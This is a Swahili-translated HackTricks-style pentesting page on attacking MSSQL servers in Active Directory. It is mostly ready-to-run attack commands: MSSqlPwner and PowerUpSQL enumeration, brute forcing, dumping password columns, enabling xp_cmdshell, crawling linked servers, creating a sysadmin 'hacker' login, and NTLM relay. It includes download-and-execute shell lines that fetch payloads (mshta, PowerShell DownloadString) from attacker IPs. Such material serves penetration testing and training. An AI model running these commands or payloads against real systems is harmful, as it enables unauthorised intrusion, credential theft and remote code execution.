# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>Matumizi Mabaya ya MSSQL AD

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**Uhesabuji / Ugunduzi wa MSSQL**

### Python

Zana ya [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) inategemea Impacket. Inaauni uthibitishaji kwa kutumia tiketi za Kerberos na mashambulizi kupitia minyororo ya seva zilizounganishwa.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>Kufanya uhesabuji kutoka kwenye mtandao bila kipindi cha kikoa

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

Moduli ya PowerShell [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) hutoa vitendaji vya ugunduzi, ukaguzi na unyonyaji kwa mazingira ya SQL Server.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>Kufanya uhesabuji kutoka kwenye mtandao bila kipindi cha kikoa

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>Kufanya uhesabuji ukiwa ndani ya kikoa

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>Matumizi Mabaya ya Msingi ya MSSQL

### <span class="translation-source-anchor" id="access-db"></span>Fikia hifadhidata

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### <span class="translation-source-anchor" id="mssql-rce"></span>Utekelezaji wa Msimbo wa Mbali (RCE) wa MSSQL

Huenda pia ikawezekana **kutekeleza amri** kwenye seva pangishi ya MSSQL kupitia `xp_cmdshell`.<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

Angalia ukurasa uliotajwa katika **sehemu inayofuata ili kujua jinsi ya kufanya hivi mwenyewe.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>Mbinu za Kimsingi za Udukuzi wa MSSQL


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>Viungo Vinavyoaminika vya MSSQL

Ikiwa mfano mmoja wa MSSQL unauamini mwingine kupitia usanidi wa seva zilizounganishwa, mtumiaji mwenye ruhusa za kutosha anaweza **kutumia uhusiano huo wa uaminifu kutekeleza hoja kwenye mfano mwingine**. Viungo hivi vinaweza kuunganishwa kwa mnyororo, na huenda vikafikia seva iliyosanidiwa vibaya ambayo mtumiaji anaweza kutekeleza amri juu yake.<sup>[[3]](#references)</sup>

**Viungo kati ya hifadhidata hufanya kazi hata katika amana za misitu tofauti.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>Matumizi Mabaya ya PowerShell

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

Zana nyingine inayoweza kutumika ni [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn):<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Unaweza kuangalia kwa urahisi viungo vinavyoaminika kwa kutumia Metasploit.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit hujaribu kutumia vibaya tu kitendakazi cha `OPENQUERY()`. Ikiwa utekelezaji wa amri kupitia `OPENQUERY()` hautafaulu, jaribu njia ya `EXECUTE` **mwenyewe**, kama ilivyoelezwa hapa chini.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="manual---openquery"></span>Mwongozo - Openquery()

Kutoka **Linux** unaweza kupata ganda la koni ya MSSQL kwa kutumia **sqsh** na **mssqlclient.py.**

Kutoka **Windows**, unaweza pia kupata viungo na kutekeleza amri mwenyewe kwa kutumia **mteja wa MSSQL kama vile** [**HeidiSQL**](https://www.heidisql.com).<sup>[[7]](#references)</sup>

_Ingia kwa kutumia uthibitishaji wa Windows:_

![Metasploit - Mwongozo - Openquery(): Ingia kwa kutumia uthibitishaji wa Windows](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="find-trustable-links"></span>Tafuta Viungo Vinavyoaminika

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![Mwongozo - Openquery() - Tafuta Viungo Vinavyoaminika: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>Tekeleza maswali kwenye kiungo kinachoaminika

Tekeleza maswali kupitia kiungo (mfano: tafuta viungo zaidi katika tukio jipya linaloweza kufikiwa):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> Angalia mahali ambapo alama za nukuu mbili na moja zimetumika; ni muhimu kuzitumia hivyo.

![Tafuta Viungo Vinavyoaminika - Tekeleza maswali kwenye kiungo kinachoaminika: Angalia mahali ambapo alama za nukuu mbili na moja zimetumika; ni muhimu kuzitumia hivyo](<../../images/image (643).png>)

Unaweza kuendelea kufuatilia kwa mkono misururu hii ya viungo vinavyoaminika.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

Ikiwa huwezi kutekeleza vitendo kama vile `exec xp_cmdshell` kupitia `OPENQUERY()`, jaribu mbinu ya `EXECUTE`.

### <span class="translation-source-anchor" id="manual---execute"></span>Mwongozo - EXECUTE

Unaweza pia kutumia vibaya viungo vinavyoaminika kwa kutumia `EXECUTE`:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>Kuongeza Haki za Mtumiaji wa Ndani

Akaunti ya huduma ya **MSSQL** mara nyingi huwa na haki ya mtumiaji ya **`SeImpersonatePrivilege`** , inayoiwezesha akaunti kuiga mteja baada ya uthibitishaji.

Mkakati ambao waandishi wengi wamebuni ni kulazimisha huduma ya SYSTEM kuthibitisha utambulisho wake kwa huduma hasidi au ya mtu-katikati ambayo mshambulizi ameunda. Kisha huduma hii hasidi inaweza kuiga huduma ya SYSTEM wakati inajaribu kuthibitisha utambulisho wake.

[SweetPotato](https://github.com/CCob/SweetPotato) hukusanya mbinu kadhaa kati ya hizi na inaweza kutekelezwa kupitia amri ya `execute-assembly` ya Beacon.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>Upelekaji Upya wa NTLM wa SCCM Management Point (Utoaji wa Siri za OSD)
Angalia jinsi majukumu chaguomsingi ya SQL ya **Management Points** za SCCM yanavyoweza kutumiwa vibaya ili kutoa siri za Akaunti ya Ufikiaji wa Mtandao na Mfuatano wa Kazi moja kwa moja kutoka kwenye hifadhidata ya tovuti:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – Seva zilizounganishwa (Injini ya Hifadhidata)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft Jifunze – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – chaguo la usanidi wa seva la xp_cmdshell](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
